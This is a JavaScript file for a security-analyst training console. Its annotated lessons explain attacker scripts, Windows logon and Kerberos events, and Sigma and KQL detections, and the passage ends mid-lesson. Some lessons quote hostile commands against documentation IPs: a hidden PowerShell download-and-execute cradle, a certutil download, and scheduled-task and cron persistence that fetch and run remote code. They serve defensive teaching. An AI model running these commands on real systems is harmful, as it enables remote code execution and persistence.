/* Annotated script-reading lessons. Original annotations written for this console.
   Sources: the lab's synthetic logs (row IDs given), scripts written for the lesson (documentation
   IPs only), three detection-homelab files bundled at build time, and synthetic Windows Security and
   Sysmon events from winevents.js (rendered as raw XML or JSON).
   Notes attach to lines by pattern, so edits to the homelab files do not misplace them; a test
   reports any note that stops matching. */
(function () {
  "use strict";

  const WL = window.SLC_WINLOG;
  const winXml = (...preds) => WL ? preds.map((p) => WL.xml(WL.find(p))).join("\n\n") : "";
  const winJson = (...preds) => WL ? preds.map((p) => WL.json(WL.find(p))).join("\n") : "";

  const LESSONS = [
    { id: "cradle", lang: "PowerShell", level: "start here", title: "The download cradle",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00591 (WS-ALICE01, parent winword.exe)" },
      intro: "A Word document started PowerShell with an encoded command. Decoded, it is one line, spread out here so each part can be read on its own.",
      code: "powershell.exe\n  -nop\n  -w hidden\n  -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...\n\nIEX (\n  New-Object Net.WebClient\n).DownloadString(\n  'http://203.0.113.88/s1'\n)",
      notes: [
        { m: "^powershell\\.exe$", flag: "info", note: "The PowerShell interpreter. On its own, normal. What matters is how it was started (the parent was winword.exe, a Word document) and with which arguments." },
        { m: "-nop", flag: "red", note: "-NoProfile: skip the user's profile scripts. Admins use it too, but together with the next two flags it is a classic attacker trio." },
        { m: "-w hidden", flag: "red", note: "-WindowStyle Hidden: no window appears, so the user sees nothing happen when they open the document." },
        { m: "-enc ", flag: "red", note: "-EncodedCommand: the script is passed as Base64 of UTF-16LE text, which hides it from anyone glancing at the command line. Decode it before judging (Toolbox: Decode)." },
        { m: "^IEX \\($", flag: "red", note: "IEX is the alias for Invoke-Expression: run a string as PowerShell code. Whatever comes back from the download is executed immediately." },
        { m: "Net\\.WebClient", flag: "info", note: "A .NET web client object, available on every Windows machine. No tools need to be dropped." },
        { m: "DownloadString", flag: "red", note: "Downloads the response body into memory as text. Nothing is written to disk, which is why this pattern is called fileless and is hard for file-based antivirus." },
        { m: "203\\.0\\.113\\.88", flag: "red", note: "The payload server. It is on the lab's threat-intel list (MalwareDownload) and other machines (WS-BOB01, WS-DAN01) connect to it. There is no network event from WS-ALICE01 itself: missing telemetry is not proof that nothing happened." },
      ],
      lookFor: ["An Office or browser process as the parent", "-nop, -w hidden, -enc together", "IEX with a download (DownloadString, iwr, Invoke-WebRequest)", "A raw IP instead of a domain"],
      quiz: [{ q: "Why does this script leave no file on disk?", options: ["DownloadString keeps the payload in memory and IEX runs it from there", "PowerShell deletes files after running them", "-nop disables disk writes"], a: 0, why: "The payload never touches disk; it is downloaded as a string and executed in memory." }],
      hunt: { label: "Find every machine that talked to the payload server", q: "DeviceNetworkEvents\n| where RemoteIP == \"203.0.113.88\"\n| summarize Connections = count(), Processes = make_set(InitiatingProcessFileName) by DeviceName" },
      detect: { label: "A detection idea (KQL)", code: "DeviceProcessEvents\n| where InitiatingProcessFileName in~ (\"winword.exe\", \"excel.exe\", \"powerpnt.exe\", \"outlook.exe\")\n| where FileName =~ \"powershell.exe\"\n| where ProcessCommandLine has_any (\"-enc\", \"-EncodedCommand\", \"-w hidden\")" },
      terms: ["encoded-powershell", "powershell", "base64"] },

    { id: "baseline", lang: "PowerShell", level: "start here", title: "Same technique, harmless job",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00596 (WS-ERIN01, parent agentexecutor.exe)" },
      intro: "Also encoded PowerShell, also started by something other than a person. Read it before you escalate it.",
      code: "powershell.exe -NoProfile -EncodedCommand RwBlAHQALQBJAHQAZQBtAFAAcgBvAHAAZQByAHQAeQ...\n\nGet-ItemProperty\n  HKLM:\\Software\\Corp\\Baseline\n| Out-File\n  C:\\ProgramData\\Corp\\baseline.txt",
      notes: [
        { m: "^powershell\\.exe -NoProfile -EncodedCommand", flag: "info", note: "The same encoding trick as the cradle. Encoding alone proves nothing: management tools encode scripts so quoting and special characters survive the command line." },
        { m: "^Get-ItemProperty$", flag: "good", note: "Reads the values of a registry key. Read-only; it changes nothing." },
        { m: "HKLM:\\\\Software\\\\Corp", flag: "good", note: "HKLM is the machine-wide part of the registry. Software\\Corp\\Baseline is the company's own key, not a security setting or a run key." },
        { m: "^\\| Out-File$", flag: "good", note: "Writes the output to a file. A local report, not a download or an execution." },
        { m: "ProgramData\\\\Corp", flag: "good", note: "A company folder. Combined with the parent process this reads as a compliance or inventory script." },
      ],
      lookFor: ["Who started it: agentexecutor.exe is the Intune management extension's script runner", "What it does after decoding: read, write, download or execute?", "Whether a change record or a known baseline job explains it"],
      quiz: [{ q: "What decides whether this encoded command is suspicious?", options: ["What it does once decoded, and which process started it", "The fact that it is encoded", "The length of the Base64"], a: 0, why: "This one only reads a company registry key and writes a local file, started by a management agent. That is alert S05 in the lab: benign." }],
      hunt: { label: "Compare every encoded command and its parent", q: "DeviceProcessEvents\n| where ProcessCommandLine has \"-enc\" or ProcessCommandLine has \"-EncodedCommand\"\n| project Timestamp, DeviceName, InitiatingProcessFileName, ProcessCommandLine" },
      terms: ["encoded-powershell", "false-positive"] },

    { id: "certutil", lang: "CMD", level: "core", title: "Living off the land: certutil",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00594 (WS-DAN01, parent excel.exe)" },
      intro: "A spreadsheet started cmd.exe, which used a built-in certificate tool to download a file. No malware was needed to fetch the malware.",
      code: "cmd.exe /c\n  certutil\n  -urlcache\n  -split\n  -f\n  http://203.0.113.88/a.bin\n  %TEMP%\\a.bin",
      notes: [
        { m: "^cmd\\.exe /c$", flag: "red", note: "Run one command and exit. The parent was excel.exe: a spreadsheet running a shell is the same red flag as Word starting PowerShell." },
        { m: "^  certutil$", flag: "red", note: "A legitimate Windows tool for certificates. Attackers use it because it is signed by Microsoft and present on every machine (living off the land)." },
        { m: "-urlcache", flag: "red", note: "Works with the URL cache; given a URL, certutil fetches it. This is the download." },
        { m: "-split", flag: "info", note: "Saves embedded parts to files. It appears in almost every copy of this download one-liner, which makes it a useful detection string." },
        { m: "^  -f$", flag: "info", note: "Force: overwrite the output file if it exists." },
        { m: "203\\.0\\.113\\.88", flag: "red", note: "The same payload server as the PowerShell cradle. The network log has the matching event: certutil.exe on WS-DAN01 fetching http://203.0.113.88/a.bin." },
        { m: "%TEMP%", flag: "red", note: "Saved to the user's temp folder, a writable place where nobody looks. Check what ran from there next." },
      ],
      lookFor: ["certutil with -urlcache and an http URL", "Office as the grandparent", "A file landing in %TEMP% or AppData"],
      quiz: [{ q: "Why do attackers like certutil for downloads?", options: ["It is a signed Windows tool present everywhere, so nothing new has to be dropped", "It is faster than a browser", "It encrypts the download"], a: 0, why: "Built-in, signed tools blend in. Detections focus on unusual arguments and parents instead." }],
      hunt: { label: "See the download in the network log", q: "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"certutil.exe\"\n| project Timestamp, DeviceName, RemoteIP, RemoteUrl" },
      detect: { label: "A detection idea (KQL)", code: "DeviceProcessEvents\n| where FileName =~ \"certutil.exe\"\n| where ProcessCommandLine has \"urlcache\" and ProcessCommandLine has \"http\"" },
      terms: ["lolbin", "process"] },

    { id: "rundll32", lang: "CMD", level: "core", title: "rundll32 and a DLL in AppData",
      source: { kind: "lab", ref: "DeviceProcessEvents PR-00599 (WS-BOB01, parent explorer.exe)" },
      intro: "One line, three clues, spread out so each can be read on its own. This is the process behind 40 connections from WS-BOB01 to the payload server.",
      code: "rundll32.exe\n  C:\\Users\\bob.okafor\\AppData\\Roaming\\\n  msupd.dll\n  ,Start",
      notes: [
        { m: "^rundll32\\.exe$", flag: "info", note: "Loads a DLL and calls one of its functions. Windows uses it constantly, so the arguments are what matter." },
        { m: "AppData\\\\Roaming", flag: "red", note: "A per-user folder anyone can write to. Real system DLLs live under C:\\Windows. Code loading from here was put there by someone." },
        { m: "msupd\\.dll", flag: "red", note: "A name chosen to look like a Microsoft update. Masquerading: plausible names in implausible places." },
        { m: "^  ,Start$", flag: "info", note: "The exported function to call. Odd or generic export names on a DLL in a user folder add to the picture." },
      ],
      lookFor: ["rundll32 loading a DLL from AppData, Temp or Downloads", "Names imitating Microsoft or vendors", "The same process making regular outbound connections"],
      quiz: [{ q: "Which part is the strongest clue?", options: ["The DLL's location in the user's AppData folder", "That rundll32 was used", "The export name Start"], a: 0, why: "rundll32 is normal; a DLL loaded from a user-writable folder is not." }],
      hunt: { label: "What is rundll32 talking to?", q: "DeviceNetworkEvents\n| where InitiatingProcessFileName =~ \"rundll32.exe\"\n| summarize Connections = count(), First = min(Timestamp), Last = max(Timestamp) by DeviceName, RemoteIP" },
      terms: ["lolbin", "c2", "beaconing"] },

    { id: "schtask", lang: "PowerShell", level: "core", title: "Persistence with a scheduled task",
      source: { kind: "lesson", ref: "Written for this lesson; documentation IP only" },
      intro: "Attackers want to survive a reboot. A scheduled task that runs at every sign-in is one of the most common ways. Homelab exercise EX02 practises detecting it.",
      code: "$action = New-ScheduledTaskAction\n  -Execute \"powershell.exe\"\n  -Argument \"-w hidden -c IEX (iwr 'http://203.0.113.77/u' -UseBasicParsing)\"\n$trigger = New-ScheduledTaskTrigger -AtLogOn\nRegister-ScheduledTask\n  -TaskName \"OneDrive Update Check\"\n  -Action $action\n  -Trigger $trigger\n  -RunLevel Highest\n  -Force",
      notes: [
        { m: "^\\$action = New-ScheduledTaskAction", flag: "info", note: "Defines what the task will run. Building it in a variable first is normal PowerShell style." },
        { m: "-Execute \"powershell\\.exe\"", flag: "red", note: "The task runs PowerShell. Legitimate tasks usually run a specific program, not a shell with inline code." },
        { m: "-Argument", flag: "red", note: "Hidden window, then download and run (iwr is Invoke-WebRequest; IEX runs the result). The same cradle idea, now repeated at every logon." },
        { m: "AtLogOn", flag: "red", note: "Runs whenever any user signs in. Persistence: the attacker's code comes back after every reboot." },
        { m: "^Register-ScheduledTask$", flag: "red", note: "Creates the task. Windows logs this (Security event 4698, and the TaskScheduler operational log), which is what EX02's detections key on." },
        { m: "OneDrive Update Check", flag: "red", note: "A believable name. Judge tasks by what they run, not what they are called." },
        { m: "RunLevel Highest", flag: "red", note: "Run with the highest privileges available to the account." },
        { m: "^  -Force$", flag: "info", note: "Overwrite a task with the same name if one exists." },
      ],
      lookFor: ["Tasks that run powershell, cmd, wscript or mshta with inline code", "Logon or boot triggers created outside software installs", "Names imitating vendors"],
      quiz: [{ q: "Which ATT&CK technique is this?", options: ["T1053.005 Scheduled Task", "T1566.002 Spearphishing Link", "T1110.003 Password Spraying"], a: 0, why: "Scheduled Task (T1053.005) serves execution, persistence and privilege escalation." }],
      detect: { label: "A detection idea (Sigma style)", code: "detection:\n  selection:\n    EventID: 4698          # a scheduled task was created\n    TaskContent|contains:\n      - 'powershell'\n      - 'iwr '\n      - 'DownloadString'\n  condition: selection" },
      terms: ["scheduled-task", "persistence"] },

    { id: "cron", lang: "Bash", level: "core", title: "Persistence with cron, and curl piped to bash",
      source: { kind: "lesson", ref: "Written for this lesson; documentation IP only" },
      intro: "The Linux version of the scheduled task. Homelab exercise EX03 practises detecting crontab changes with auditd.",
      code: "#!/bin/bash\nexisting=$(crontab -l 2>/dev/null)\nschedule='*/10 * * * *'\npayload='curl -fsSL http://203.0.113.77/k.sh | bash'\nprintf '%s\\n%s %s\\n' \"$existing\" \"$schedule\" \"$payload\" | crontab -",
      notes: [
        { m: "^#!/bin/bash$", flag: "info", note: "The shebang: run this file with bash." },
        { m: "crontab -l 2>/dev/null", flag: "info", note: "List the user's current cron jobs, hiding the error if there are none (2>/dev/null sends error output nowhere). The attacker keeps existing jobs so nothing looks broken." },
        { m: "^schedule=", flag: "red", note: "The five cron fields: minute, hour, day of month, month, day of week. */10 * * * * means every 10 minutes, all day, every day." },
        { m: "^payload=", flag: "red", note: "curl -fsSL downloads quietly (-f fail on HTTP errors, -s silent, -S still show errors, -L follow redirects), and | bash runs whatever comes back. Nothing is saved to disk, and the server can change the payload at any time." },
        { m: "\\| crontab -$", flag: "red", note: "Install the combined list as the user's crontab from standard input. On disk this rewrites the user's file under /var/spool/cron, which auditd can watch." },
      ],
      lookFor: ["curl or wget piped into sh or bash", "crontab written from stdin or a file", "Jobs on short repeating schedules contacting raw IPs"],
      quiz: [{ q: "What does */10 in the first cron field mean?", options: ["Every 10 minutes", "At 10 past each hour", "Ten times a day"], a: 0, why: "The first field is minutes; */10 means every tenth minute." }],
      detect: { label: "A detection idea (auditd rule)", code: "-w /var/spool/cron/crontabs/ -p wa -k cron_persistence\n# then alert on writes by unexpected processes or users" },
      terms: ["scheduled-task", "persistence"] },

    { id: "python-failures", lang: "Python", level: "start here", title: "An analyst's script: failures per IP",
      source: { kind: "lesson", ref: "Written for this lesson" },
      intro: "Not every script is an attack. Analysts write small scripts to answer questions when a SIEM is not available, for example over a CSV export. Compare it with the one-line KQL at the end.",
      code: "import csv\nfrom collections import Counter\n\nfailures = Counter()\nwith open(\"signins.csv\", newline=\"\") as f:\n    for row in csv.DictReader(f):\n        if row[\"ResultType\"] != \"0\":\n            failures[row[\"IPAddress\"]] += 1\n\nfor ip, n in failures.most_common(5):\n    print(f\"{ip}\\t{n}\")",
      notes: [
        { m: "^import csv$", flag: "good", note: "Python's built-in CSV reader. No third-party packages needed." },
        { m: "Counter$", flag: "good", note: "A dictionary that counts things. Perfect for \"how many per IP\"." },
        { m: "^failures = Counter\\(\\)$", flag: "info", note: "An empty counter: IP address to number of failures." },
        { m: "with open", flag: "info", note: "Open the export. with closes the file automatically; newline=\"\" is what the csv module expects." },
        { m: "DictReader", flag: "info", note: "Each row becomes a dictionary keyed by the header, so you write row[\"ResultType\"] instead of row[6]." },
        { m: "!= \"0\"", flag: "info", note: "A failure is any result code other than \"0\". Note the quotes: in the export, as in SigninLogs, ResultType is text." },
        { m: "\\+= 1$", flag: "info", note: "Count one more failure for this IP." },
        { m: "most_common\\(5\\)", flag: "good", note: "The five IPs with the most failures, largest first: the same as top 5 in KQL." },
        { m: "print", flag: "info", note: "Tab-separated output, easy to paste into a ticket or a spreadsheet." },
      ],
      lookFor: ["Read scripts before running them, even helpful ones", "Know which columns are text and which are numbers", "Prefer the SIEM query when you have one: it is logged and repeatable"],
      quiz: [{ q: "What is the KQL equivalent?", options: ["SigninLogs | where ResultType != \"0\" | summarize count() by IPAddress | top 5 by count_", "SigninLogs | count", "SigninLogs | where ResultType == 0 | take 5"], a: 0, why: "Filter the failures, count per IP, take the top five." }],
      hunt: { label: "Run the KQL version", q: "SigninLogs\n| where ResultType != \"0\"\n| summarize Failures = count() by IPAddress\n| top 5 by Failures" },
      terms: ["log", "kql"] },

    { id: "netcmds", lang: "Bash", level: "start here", title: "Network triage commands",
      source: { kind: "lesson", ref: "Written for this lesson. Run only on machines you own or the isolated lab" },
      intro: "The commands to answer the first network questions on a Linux host: who am I on the network, where does traffic go, what is connected, and can I reach a service. macOS equivalents are in the notes.",
      code: "ip -brief address\nip route\nss -tunap\ndig +short example.com\nnc -vz 10.70.0.30 3389\ncurl -sI https://example.com",
      notes: [
        { m: "^ip -brief address$", flag: "info", note: "This machine's interfaces and IP addresses with their prefix (for example 10.70.0.20/24). The prefix tells you the local subnet. macOS: ifconfig." },
        { m: "^ip route$", flag: "info", note: "Where traffic goes: the default route is the gateway to everything outside the subnet. macOS: netstat -rn." },
        { m: "^ss -tunap$", flag: "info", note: "TCP and UDP sockets, numeric, all states, with the owning process. The quickest way to see an unexpected listener or connection. Needs root to see other users' processes. macOS: lsof -i -P." },
        { m: "^dig \\+short", flag: "info", note: "Resolve a name to addresses with DNS. If a suspicious domain resolves, note the IP and check it, but do not browse to it." },
        { m: "^nc -vz", flag: "info", note: "Test whether a TCP port answers, without sending data: here RDP (3389) on the homelab's Windows VM. Never probe attacker infrastructure from your own machine; that is what isolated tooling and threat intel are for." },
        { m: "^curl -sI", flag: "info", note: "Fetch only the HTTP headers: status code, server, redirects. Useful for checking your own services." },
      ],
      lookFor: ["Listeners you cannot explain (ss -tlnp)", "Connections from processes that should not talk to the network", "Your own subnet and gateway, so you know what internal means"],
      quiz: [{ q: "Which command shows which process owns a network connection on Linux?", options: ["ss -tunap", "ip route", "dig +short"], a: 0, why: "ss with -p shows the process for each socket." }],
      terms: ["ip-address", "subnet", "port", "dns", "tcp"] },

    { id: "sigma-ex01", lang: "Sigma", level: "core", title: "Read a real Sigma rule: LSASS dump via comsvcs",
      source: { kind: "homelab", file: "sigma_ex01" },
      intro: "A Sigma rule from the detection-homelab project, written alongside this console. Sigma describes what to look for in a vendor-neutral way; tools convert it to KQL, Splunk SPL and others.",
      notes: [
        { m: "^title:", flag: "info", note: "What the rule detects, in plain words. It becomes the alert name." },
        { m: "^id:", flag: "info", note: "A unique ID so the rule can be tracked across conversions and versions." },
        { m: "^status:", flag: "info", note: "experimental means not yet proven against real data. It moves to test, then stable, as it earns trust." },
        { m: "^references:", flag: "info", note: "Where the behaviour is documented: the ATT&CK technique and the Atomic Red Team test that reproduces it." },
        { m: "attack\\.t1003\\.001", flag: "info", note: "The ATT&CK technique tag: T1003.001 OS Credential Dumping, LSASS Memory." },
        { m: "^logsource:", flag: "info", note: "Which logs the rule needs. If you do not collect them, the rule can never fire: coverage starts with telemetry." },
        { m: "category: process_creation", flag: "info", note: "Process start events: Sysmon event 1, Windows event 4688, or EDR process tables like DeviceProcessEvents." },
        { m: "^detection:", flag: "info", note: "The logic. Named selections are defined below and combined by the condition." },
        { m: "Image\\|endswith", flag: "info", note: "The process path ends with \\rundll32.exe. The |endswith modifier matches the end of the field." },
        { m: "OriginalFileName", flag: "good", note: "Also match the name compiled into the file. This catches a renamed copy of rundll32, a common evasion." },
        { m: "CommandLine\\|contains: 'comsvcs'", flag: "info", note: "comsvcs.dll appears on the command line: the DLL whose MiniDump export writes a memory dump." },
        { m: "'MiniDump'", flag: "info", note: "Calling the export by name." },
        { m: "'#24'", flag: "good", note: "Calling the same export by its ordinal number (24) instead of its name, a simple evasion the rule anticipates." },
        { m: "-4294967272", flag: "good", note: "An obfuscated ordinal: in 32-bit arithmetic -4294967272 wraps around to 24. Good rules learn from the evasions people actually use." },
        { m: "^    condition:", flag: "info", note: "all of selection_* means every selection must match: right program, right DLL, right export." },
        { m: "^falsepositives:", flag: "info", note: "What legitimate activity could trigger it. \"None expected\" is a strong claim to test in the lab." },
        { m: "^level:", flag: "info", note: "Severity when it fires. high means a person should look soon." },
      ],
      lookFor: ["Does the logsource match telemetry you actually collect?", "Does it catch the obvious evasions (renamed binaries, ordinals)?", "Are the false positives honest?"],
      quiz: [{ q: "Why does the rule also check OriginalFileName?", options: ["To catch a renamed copy of rundll32", "Because Image is not logged", "To lower the severity"], a: 0, why: "Renaming rundll32.exe changes Image, but not the original file name embedded in the binary." }],
      terms: ["sigma", "detection-rule", "lsass", "credential-dumping"] },

    { id: "kql-ex01", lang: "KQL", level: "core", title: "Read a real KQL detection",
      source: { kind: "homelab", file: "kql_ex01", section: ["A1\\.", "A2\\."] },
      intro: "The Defender XDR version of the same detection, from the detection-homelab project. This is the query a SOC would schedule as an analytics rule.",
      notes: [
        { m: "^DeviceProcessEvents$", flag: "info", note: "Defender for Endpoint's process-start table: one row per process launched." },
        { m: "ago\\(7d\\)", flag: "info", note: "Only the last seven days. Always bound time: it keeps queries fast and results relevant." },
        { m: "FileName =~ \"rundll32\\.exe\" or ProcessVersionInfoOriginalFileName", flag: "good", note: "=~ is a case-insensitive equals. Checking the original file name as well catches a renamed rundll32, exactly as the Sigma rule does." },
        { m: "has \"comsvcs\"", flag: "info", note: "has matches whole terms in the command line and is fast because it uses the term index." },
        { m: "contains \"#24\"", flag: "good", note: "contains is a substring match, needed here because #24 is not a whole term for has. The same ordinal evasion as in the Sigma rule." },
        { m: "^\\| project", flag: "info", note: "Keep only the columns an analyst needs to triage: when, where, who, the command, and what started it." },
        { m: "ReportId", flag: "info", note: "Defender's event ID, needed to link the result back to the event and to take action from it." },
      ],
      lookFor: ["Bounded time window", "has for fast whole-term matching, contains only where needed", "A project that gives the analyst enough to triage without another query"],
      quiz: [{ q: "Why is contains used for \"#24\" instead of has?", options: ["has matches whole terms, and #24 is not a whole term", "contains is faster", "has does not work on command lines"], a: 0, why: "has uses word boundaries; a fragment like #24 needs a substring match." }],
      terms: ["kql", "mde", "detection-rule"] },

    { id: "wazuh-setup", lang: "Bash", level: "stretch", title: "Read a lab setup script",
      source: { kind: "homelab", file: "wazuh_setup" },
      intro: "The first part of the detection-homelab Wazuh server setup script. Reading infrastructure scripts carefully is part of the job: what does it install, what does it open, and what does it do with secrets?",
      notes: [
        { m: "^#!/usr/bin/env bash", flag: "info", note: "Run with whichever bash is first on PATH; more portable than a fixed /bin/bash." },
        { m: "^# NOT RUN YET", flag: "info", note: "An honest status line. Scripts that describe their own state save the next reader a lot of guessing." },
        { m: "dashboard listens on the lab IP only", flag: "good", note: "Binding services to the lab network instead of every interface is a security decision worth stating in the header." },
        { m: "ufw allows", flag: "good", note: "A host firewall limited to the lab subnet: least exposure by default." },
        { m: "^# Credentials:", flag: "good", note: "Says exactly where the generated password appears and that the script never copies or logs it. Look for this in any script that handles secrets." },
        { m: "^set -euo pipefail$", flag: "good", note: "Stop on the first error (-e), on an undefined variable (-u), and when any command in a pipeline fails (pipefail). Without it, a failed step can be silently ignored." },
        { m: "^source ", flag: "info", note: "Load shared helper functions from lib.sh, kept next to this script." },
        { m: "^need_root$", flag: "info", note: "A helper that refuses to continue unless run as root, because it installs packages and changes system settings." },
        { m: "uname -m", flag: "info", note: "Check the CPU architecture is ARM64 (aarch64), and warn rather than fail if it is not." },
        { m: "^apt-get install", flag: "info", note: "Installs packages from the distribution's repositories. -y answers yes, so it runs unattended." },
        { m: "mktemp -d", flag: "good", note: "A fresh, uniquely named working directory, so repeated runs do not collide." },
        { m: "systemctl is-active --quiet", flag: "good", note: "Idempotence: only install if the service is not already running, so the script is safe to run twice." },
        { m: "sed -i -E", flag: "info", note: "Edit a config file in place with a regular expression: here, set the indexer's Java heap to 4 GB." },
      ],
      lookFor: ["set -euo pipefail at the top", "What it installs, from where, and whether it is pinned", "What it opens on the network", "What it does with credentials"],
      quiz: [{ q: "What does set -u do?", options: ["Stops the script when it uses an undefined variable", "Runs every command as the current user", "Prints each command before running it"], a: 0, why: "-u treats unset variables as errors. -x is the option that prints commands." }],
      terms: ["homelab", "wazuh", "firewall"] },

    /* ---------- Windows event logs: raw events from winevents.js, read field by field ---------- */
    { id: "win-4624", lang: "XML", group: "Windows event logs", level: "start here", title: "Read a logon event (4624)",
      source: { kind: "winlog", ref: "Synthetic Security event from DC01, 18 November 01:27 UTC (Windows logs page). Written for this console." },
      intro: "One successful logon on the domain controller, exactly as Event Viewer's XML view shows it. The System block is the same shape for every event; the EventData block is what this event ID adds.",
      code: winXml((e) => e.id === 4624 && e.data.TargetUserName === "adm-tmp"),
      notes: [
        { m: "^<Event xmlns", flag: "info", note: "Every Windows event is one small XML document. Tools such as wevtutil, Get-WinEvent and log shippers all start from this shape." },
        { m: "Security-Auditing", flag: "info", note: "The provider: the part of Windows that wrote the event. Security-Auditing writes the logon, process and account events in the Security log." },
        { m: "<EventID>4624<", flag: "info", note: "4624: an account logged on successfully. The event ID tells you which fields follow in EventData." },
        { m: "<Keywords>0x8020", flag: "info", note: "0x8020000000000000 marks Audit Success. Failures (such as 4625) carry 0x8010000000000000." },
        { m: "TimeCreated", flag: "red", note: "When it happened, in UTC (the Z at the end). 01:27 at night, on a domain controller. Always say UTC in your notes; the server's local time does not matter." },
        { m: "<EventRecordID>", flag: "info", note: "A running number per log on this machine. Records are written in order, so a jump or a restart in the numbers is worth noticing." },
        { m: "<Computer>DC01", flag: "red", note: "Where the logon landed: the domain controller. Interactive logons to a DC should come only from a short list of named admins." },
        { m: "SubjectUserName\">DC01\\$", flag: "info", note: "The subject is the machine itself reporting the logon. For 4624 the account that matters is the Target, below." },
        { m: "TargetUserName\">adm-tmp", flag: "red", note: "The account that logged on. adm-tmp did not exist six minutes earlier: the account-creation lesson shows who made it." },
        { m: "TargetLogonId", flag: "info", note: "The ID of the session this logon created. Every later event in that session carries the same value as SubjectLogonId: the 4672 right after, the 4688 process starts, even the 1102 that cleared the log." },
        { m: "LogonType\">10<", flag: "red", note: "Logon type 10 is Remote Desktop. Type 2 is at the keyboard, type 3 is a network logon such as a file share." },
        { m: "LogonProcessName", flag: "info", note: "User32 is the interactive logon path (keyboard or RDP). The trailing space is really there in Windows' value; match with trim or startswith." },
        { m: "AuthenticationPackageName", flag: "info", note: "Negotiate lets Windows choose Kerberos or NTLM. NTLM on its own between domain machines is worth a second look." },
        { m: "IpAddress\">10\\.20\\.1\\.12<", flag: "red", note: "The source of the RDP session: 10.20.1.12 is WS-BOB01, an ordinary user's workstation that started beaconing the night before. Workstations should not RDP to domain controllers." },
        { m: "ElevatedToken\">%%1842", flag: "red", note: "%%1842 means Yes: the session got a full administrator token. %%1843 would mean No. The %% values are message codes that Event Viewer translates into words." },
      ],
      lookFor: ["LogonType: how the account got in", "TargetUserName and IpAddress: who, and from where", "TargetLogonId: the key that ties the rest of the session together", "Time and target: a DC at night deserves a look"],
      quiz: [{ q: "Which field tells you this logon was Remote Desktop?", options: ["LogonType 10", "LogonProcessName User32", "AuthenticationPackageName Negotiate"], a: 0, why: "LogonType carries the answer. User32 appears for keyboard logons too, and Negotiate is used by almost everything." }],
      hunt: { label: "What did adm-tmp run? (the EDR table agrees)", q: "DeviceProcessEvents\n| where AccountName == \"adm-tmp\"\n| project Timestamp, DeviceName, InitiatingProcessFileName, ProcessCommandLine" },
      detect: { label: "A detection idea (KQL over Sentinel's SecurityEvent table)", code: "SecurityEvent\n| where EventID == 4624 and LogonType == 10\n| where Computer in~ (\"DC01.corp.example\")\n| where TargetUserName !in~ (\"grace.lee\")   // the named DC admins\n| project TimeGenerated, Computer, TargetUserName, IpAddress" },
      terms: ["windows-event-log", "event-id", "logon-type", "logon-id", "domain-controller"] },

    { id: "win-4625", lang: "XML", group: "Windows event logs", level: "core", title: "A failed logon and an admin logon (4625, 4672)",
      source: { kind: "winlog", ref: "Synthetic Security events from DC01, 18 November 01:21 UTC (Windows logs page). Written for this console." },
      intro: "Two events 35 seconds apart on DC01. First a service account fails to log on from a workstation; then a different service account succeeds (its 4624 is on the Windows logs page) and Windows records that the session holds admin rights.",
      code: winXml((e) => e.id === 4625 && e.host === "DC01", (e) => e.id === 4672 && e.data.SubjectUserName === "svc-backup"),
      notes: [
        { m: "<EventID>4625<", flag: "info", note: "4625: an account failed to log on." },
        { m: "<Keywords>0x8010", flag: "info", note: "Audit Failure. Filtering on this keyword finds every failed audit, whatever the event ID." },
        { m: "TargetUserName\">svc-sql", flag: "red", note: "A service account. Services log on with a stored password; a wrong password for one, from a workstation, at 01:21, means a person is typing or guessing it." },
        { m: "\"Status\">0xc000006d", flag: "info", note: "The general reason: bad user name or password. SubStatus says which." },
        { m: "SubStatus\">0xc000006a", flag: "red", note: "0xC000006A: the account exists and the password is wrong. 0xC0000064 would mean no such account. An attacker who cracked one service ticket often tries the result on the others." },
        { m: "LogonType\">3<", flag: "info", note: "Type 3, network logon: credentials sent over the network, no desktop." },
        { m: "LogonProcessName\">NtLmSsp", flag: "info", note: "The NTLM logon path. Tools that log on with a password or a hash often use NTLM rather than Kerberos." },
        { m: "AuthenticationPackageName\">NTLM", flag: "red", note: "NTLM between domain machines, where Kerberos would normally be used, is a common sign of a tool or of pass-the-hash." },
        { m: "WorkstationName\">WS-BOB01", flag: "info", note: "The client's own name for itself. It can be faked, so trust IpAddress more." },
        { m: "IpAddress\">10\\.20\\.1\\.12<", flag: "red", note: "WS-BOB01 again: the same workstation that requested service tickets for four service accounts the night before." },
        { m: "<EventID>4672<", flag: "info", note: "4672: special privileges were assigned to a new logon. Windows writes it right after a 4624 when the session holds admin-level rights." },
        { m: "SubjectUserName\">svc-backup", flag: "red", note: "svc-backup logged on from WS-BOB01 35 seconds after svc-sql failed, and it is an administrator. A backup account that is also a domain admin is a common, dangerous shortcut." },
        { m: "SubjectLogonId\">0x8a3f21", flag: "info", note: "The same value as the TargetLogonId of svc-backup's 4624. Follow it: the account creation and the group change that come next carry it too." },
        { m: "SeBackupPrivilege", flag: "info", note: "Read any file regardless of its permissions. Useful for backups, and for copying the AD database." },
        { m: "SeDebugPrivilege", flag: "red", note: "Open and read any process, including LSASS. This one privilege is why admin sessions matter so much." },
      ],
      lookFor: ["4625 SubStatus: wrong password versus unknown account", "Service accounts failing from workstations", "NTLM where Kerberos is expected", "4672 straight after a 4624: an admin session, joined on the logon ID"],
      quiz: [{ q: "What does SubStatus 0xC000006A tell you?", options: ["The account exists and the password was wrong", "The account does not exist", "The account is locked out"], a: 0, why: "0xC000006A is a bad password for a real account. 0xC0000064 is an unknown account and 0xC0000234 is locked out." }],
      detect: { label: "A detection idea (KQL over SecurityEvent)", code: "SecurityEvent\n| where EventID == 4625 and LogonType == 3\n| where TargetUserName startswith \"svc-\"\n| summarize Failures = count(), Codes = make_set(SubStatus) by TargetUserName, IpAddress, WorkstationName" },
      terms: ["logon-type", "ntlm", "special-privileges", "service-account"] },

    { id: "win-kerberoast", lang: "XML", group: "Windows event logs", level: "core", title: "Kerberoasting in the domain controller's log (4768, 4769)",
      source: { kind: "winlog", ref: "Synthetic Security events from DC01, 17 November 01:12 UTC (Windows logs page). Written for this console." },
      intro: "A ticket-granting ticket for bob.okafor, then the first of four service tickets his machine asked for in under three seconds. Kerberos events are written on the domain controller, not on the client.",
      code: winXml((e) => e.id === 4768 && e.t.startsWith("2026-11-17T01:12"), (e) => e.id === 4769 && e.data.ServiceName === "svc-sql" && e.data.TargetUserName.startsWith("bob")),
      notes: [
